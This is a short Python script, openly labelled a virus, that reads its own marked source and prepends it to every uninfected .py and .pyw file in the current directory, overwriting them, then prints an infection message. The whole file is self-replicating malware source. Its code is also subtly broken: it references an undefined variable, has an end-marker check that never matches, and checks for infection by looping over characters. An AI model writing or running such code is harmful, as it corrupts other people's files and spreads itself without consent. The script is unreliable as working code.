#VIRUS SAYYS HI
import sys
import glob

with_code = []

with open(sys.argv[0], 'r') as f:
    lines = f.readlines()

self_replicating_part = False
for line in lines:
    if line.strip() == '#VIRUS SAYYS HI':
        self_replicating_part = True
    if self_replicating_part:
        with_code.append(line)
    if line.strip() == '#VIRUS SAYYS BYE!\n':
        break

Python_files = glob.glob('*.py') + glob.glob('*.pyw')

for file in Python_files:
    with open(file, 'r') as f:
        file_code = f.read()
    
    infected = False
    
    for line in file_code:
        if line.strip() == "#VIRUS SAYYS HI\n":
            infected = True
            break
    
    if not infected:
        final_code = []
        final_code.extend(virus_code)
        final_code.append('\n')
        final_code.append(file_code)

        with open(file, 'w') as f:
            f.writelines(final_code)
        
def malicius_code():
    print("YOU HAVE BEEN INFECTED BY A VIRUS!")


malicius_code()
#VIRUS SAYYS BYE!